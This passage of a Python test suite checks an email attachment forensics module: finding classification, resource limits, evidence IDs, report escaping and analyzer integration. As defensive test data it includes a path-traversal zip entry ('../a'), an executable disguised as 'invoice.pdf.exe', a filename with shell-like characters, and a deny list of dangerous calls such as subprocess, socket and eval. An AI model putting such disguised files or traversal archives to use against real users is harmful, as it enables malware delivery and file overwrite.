    def test_plain_script_is_observation_only(self):
        f = find(run(("a.js", b"var x = 1;\nconsole.log(x);\n")), "script_content")[0]
        self.assertEqual(f["classification"], "confirmed_observation")
        self.assertEqual(f["severity"], "low")

    def test_scripts_never_executed_flag(self):
        for f in run(("a.vbs", b"WScript.Echo 1"))["findings"]:
            self.assertFalse(f["provenance"]["executed_content"])


class RobustnessTests(unittest.TestCase):
    def test_skipped_attachment_is_gap(self):
        res = AF.analyze(parsed={"attachments": [{"filename": "big.zip", "size": 99, "data": b"", "skipped": "attachment_too_large"}]})
        self.assertEqual(res["status"], "partial")
        self.assertIsNone(res["attachments"][0]["sha256"])
        self.assertEqual(find(res, "attachment_not_inspected")[0]["classification"], "unsupported_inspection")

    def test_oversized_attachment(self):
        with mock.patch.object(AF, "MAX_ATTACH_BYTES", 10):
            res = run(("a.bin", b"x" * 100))
        self.assertEqual(res["status"], "partial")

    def test_one_failure_does_not_stop_others(self):
        real = AF._inspect_bytes
        def boom(cx, data, name, *a, **k):
            if name == "bad.pdf":
                raise RuntimeError("x")
            return real(cx, data, name, *a, **k)
        with mock.patch.object(AF, "_inspect_bytes", side_effect=boom):
            res = run(("bad.pdf", PDF_PLAIN), ("ok.exe", PE))
        self.assertEqual([a["status"] for a in res["attachments"]][0], "failed")
        self.assertIn("executable_content", subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_garbage_input_never_raises(self):
        for p in ({"attachments": "bad"}, {"attachments": [None, 1, {"filename": None, "data": "str"}]}, "x", None):
            self.assertIn(AF.analyze(raw=b"\xff\x00", parsed=p)["status"], ("ok", "partial", "failed", "not_applicable"))

    def test_attachment_limit(self):
        with mock.patch.object(AF, "MAX_ATTACHMENTS", 2):
            res = run(*[("f%d.txt" % i, b"text here\n" * 5) for i in range(5)])
        self.assertIn("attachment_limit", res["limits_hit"])
        self.assertEqual(res["status"], "partial")

    def test_findings_cap(self):
        with mock.patch.object(AF, "MAX_FINDINGS", 2):
            res = run(*[("a%d.pdf" % i, PE) for i in range(5)])
        self.assertEqual(len(res["findings"]), 2)
        self.assertIn("findings_limit", res["limits_hit"])

    def test_deterministic_ids(self):
        a, b = run(("x.pdf", PE), ("y.zip", make_zip([("../a", b"x")]))), run(("x.pdf", PE), ("y.zip", make_zip([("../a", b"x")])))
        self.assertEqual([(f["evidence_id"], f["subtype"]) for f in a["findings"]], [(f["evidence_id"], f["subtype"]) for f in b["findings"]])
        self.assertEqual([f["evidence_id"] for f in a["findings"]], ["AF%d" % i for i in range(1, len(a["findings"]) + 1)])


class EvidenceReportIntegrationTests(unittest.TestCase):
    def setUp(self):
        self.res = run(("invoice.pdf", PE), ("e.zip", b"PK\x03\x04" + b"junk" * 10))

    def test_finding_structure(self):
        for f in self.res["findings"]:
            for k in ("evidence_id", "category", "classification", "severity", "confidence", "attachment", "observed", "inferred", "explanation", "observed_utc", "provenance", "limitations"):
                self.assertIn(k, f)
            self.assertIn(f["classification"], ("confirmed_observation", "suspicious_indicator", "unsupported_inspection"))
            self.assertFalse(f["provenance"]["extracted_to_disk"])
        self.assertEqual(self.res["findings"][0]["attachment"]["sha256"], hashlib.sha256(PE).hexdigest())

    def test_report(self):
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": self.res}))
        self.assertIn("Attachment forensics (Phase 8.4)", md)
        self.assertIn("Incomplete", md)
        self.assertEqual(report.attachment_forensics_md({}), [])
        self.assertEqual(report.attachment_forensics_md({"attachment_forensics": {"status": "not_applicable"}}), [])
        self.assertEqual(report.attachment_forensics_md({"attachment_forensics": "junk"}), [])

    def test_report_escaping(self):
        res = run(("a|b`c.exe", PE))
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": res}))
        self.assertNotIn("a|b`c", md)

    def test_failed_state_in_report_and_evidence(self):
        import investigation_agent as ia
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": AF.failure_result("Boom")}))
        self.assertIn("not a clean result", md)
        reg, fnd = ia.build_scan_evidence({"scan_id": ia.scan_id_for(b"x"), "attachment_forensics": AF.failure_result("Boom")})
        self.assertTrue([e for e in reg if e["type"] == "AF" and e["status"] == "failed"])
        self.assertTrue([f for f in fnd if f["kind"] == "uncertain"])

    def test_evidence_builder_valid_register(self):
        import investigation_agent as ia
        sid = ia.scan_id_for(b"x")
        reg, fnd = ia.build_scan_evidence({"scan_id": sid, "attachment_forensics": self.res})
        self.assertTrue([e for e in reg if e["type"] == "AF"])
        self.assertTrue([f for f in fnd if f["kind"] == "suspicious"])
        self.assertTrue([f for f in fnd if f["kind"] == "uncertain"])      # partial -> uncertainty
        self.assertEqual(ia.validate_scan_register({"scan_id": sid, "evidence_register": reg, "scan_findings": fnd}), [])

    def test_af_evidence_is_appended_after_existing_evidence(self):
        import investigation_agent as ia
        base = {"scan_id": ia.scan_id_for(b"x")}
        without, _ = ia.build_scan_evidence(dict(base))
        withaf, _ = ia.build_scan_evidence(dict(base, attachment_forensics=self.res))
        self.assertEqual([e["id"] for e in withaf[:len(without)]], [e["id"] for e in without])
        self.assertTrue(all(e["type"] == "AF" for e in withaf[len(without):]))

    def test_no_evidence_when_absent_or_clean(self):
        import investigation_agent as ia
        for af in (AF.analyze(), run(("n.txt", b"plain text\n" * 5))):
            reg, _ = ia.build_scan_evidence({"scan_id": ia.scan_id_for(b"x"), "attachment_forensics": af})
            self.assertFalse([e for e in reg if e["type"] == "AF"])

    def test_analyzer_integration_and_no_score_change(self):
        import analyzer
        m = EmailMessage()
        m["From"], m["To"], m["Subject"] = "a@example.test", "b@example.test", "s"
        m.set_content("see attached")
        m.add_attachment(PE, maintype="application", subtype="octet-stream", filename="invoice.pdf.exe")
        raw = m.as_bytes()
        a = analyzer.analyze_email(raw, "t.eml")
        self.assertIn("attachment_forensics", a)
        self.assertIn("html_smuggling", a)
        self.assertIn("qr_phishing", a)
        self.assertGreater(a["attachment_forensics"]["finding_count"], 0)
        with mock.patch.object(AF, "analyze", return_value=AF.analyze()):
            b = analyzer.analyze_email(raw, "t.eml")
        self.assertEqual(a["score"], b["score"])

    def test_detector_failure_is_not_clean(self):
        import analyzer
        with mock.patch.object(AF, "_analyze", side_effect=RuntimeError("x")):
            res = analyzer.analyze_email(b"From: a@example.test\r\nSubject: s\r\n\r\nhi", "t.eml")
        self.assertEqual(res["attachment_forensics"]["status"], "failed")


class SourceSafetyTests(unittest.TestCase):
    def test_no_dangerous_calls(self):
        src = open(AF.__file__, encoding="utf-8").read()
        for bad in ("subprocess", "os.system", "webbrowser", "urlopen", "requests", "socket", "tempfile", "extractall", "eval(", "exec("):
            self.assertNotIn(bad, src.replace("urlsplit", ""), bad)


if __name__ == "__main__":
    unittest.main()
